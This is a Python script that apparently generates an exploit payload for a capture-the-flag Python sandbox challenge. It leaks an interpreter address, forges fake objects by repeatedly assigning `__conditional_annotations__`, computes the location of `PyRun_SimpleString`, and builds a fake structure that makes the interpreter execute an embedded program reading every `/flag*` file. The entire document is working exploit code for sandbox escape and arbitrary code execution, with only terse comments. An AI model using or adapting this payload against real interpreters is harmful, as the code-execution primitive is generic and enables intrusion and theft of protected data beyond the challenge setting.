PYRUNOFF=3881444   # PyRun_SimpleString = int0 - PYRUNOFF
FT=32; TPRC=200; ZLEN=256
# flag reader: pure file I/O, no exec/fork
QCODE=b'import os,glob\nfor f in glob.glob("/flag*"):os.write(1,open(f,"rb").read())'
QLIT='b"'+''.join('\\x%02x'%c for c in QCODE)+'"'
def ptr_build(dst, srcvar):
    s=[("_v0=%s&255"%srcvar)]
    for i in range(1,8): s.append("_v%d=%s>>%d&255"%(i,srcvar,8*i))
    s.append("%s=%s"%(dst,"+".join('b"%%c"%%_v%d'%i for i in range(8))))
    return ";".join(s)
def hexval(dst,c):
    s=['_g%d=%s>"%s"'%(i,c,d) for i,d in enumerate("0123456789abcde")]
    s.append("%s=%s"%(dst,"+".join("_g%d"%i for i in range(15))))
    return ";".join(s)
def build_payload(DQ,DZ):
    P=[]
    P.append('*_u,dB,dA,d9,d8,d7,d6,d5,d4,d3,d2,d1,d0,_g="%s"%__loader__')
    for name,c in [("_hB","dB"),("_hA","dA"),("_h9","d9"),("_h8","d8"),("_h7","d7"),("_h6","d6"),
                   ("_h5","d5"),("_h4","d4"),("_h3","d3"),("_h2","d2"),("_h1","d1"),("_h0","d0")]:
        P.append(hexval(name,c))
    P.append("L=_hB*16**11+_hA*16**10+_h9*16**9+_h8*16**8+_h7*16**7+_h6*16**6+_h5*16**5+_h4*16**4+_h3*16**3+_h2*16**2+_h1*16+_h0")
    P.append('q=b"\\x00"*256')
    P.append("_qd=L-%d"%DQ)
    P.append(ptr_build("_pl","_qd"))
    P.append('fs_leak=b"\\xff\\xff\\xff\\xff\\x00\\x00\\x00\\x00"+_pl+b"\\x00"*80')
    P.append("__conditional_annotations__=fs_leak")
    P.append("a:b")
    P.append("_b0,_b1,_b2,_b3,_b4,_b5,_b6,_b7,*_rq=q")
    P.append("int0=_b0+_b1*256+_b2*65536+_b3*16777216+_b4*4294967296+_b5*1099511627776+_b6*281474976710656+_b7*72057594037927936")
    P.append("_pr=int0-%d"%PYRUNOFF)   # PyRun_SimpleString addr
    P.append("Q="+QLIT)                # flag reader global
    P.append("Zdata=L-%d"%DZ)
    P.append("_zt=Zdata+%d"%FT)
    P.append(ptr_build("_pt","_zt"))
    P.append(ptr_build("_pz","Zdata"))
    P.append(ptr_build("_ps","_pr"))
    # command "exec(Q)" byte0 pre-decremented e->d : "dxec(Q)\x00"
    P.append('Z=b"dxec\\x28Q\\x29\\x00"+_pt+_pz+b"\\x01\\x00\\x00\\x00\\x00\\x00\\x00\\x00"+b"\\x00"*%d+_ps+b"\\x00"*%d'%(TPRC, ZLEN-32-TPRC-8))
    P.append('fs_rce=b"\\xff\\x00\\x00\\x00\\x00\\x00\\x00\\x00"+_pz+b"\\x00"*80')
    P.append("__conditional_annotations__=fs_rce")
    P.append("c:d")
    return ";".join(P)
import sys
DQ=int(sys.argv[1]); DZ=int(sys.argv[2])
sys.stdout.write(build_payload(DQ,DZ))
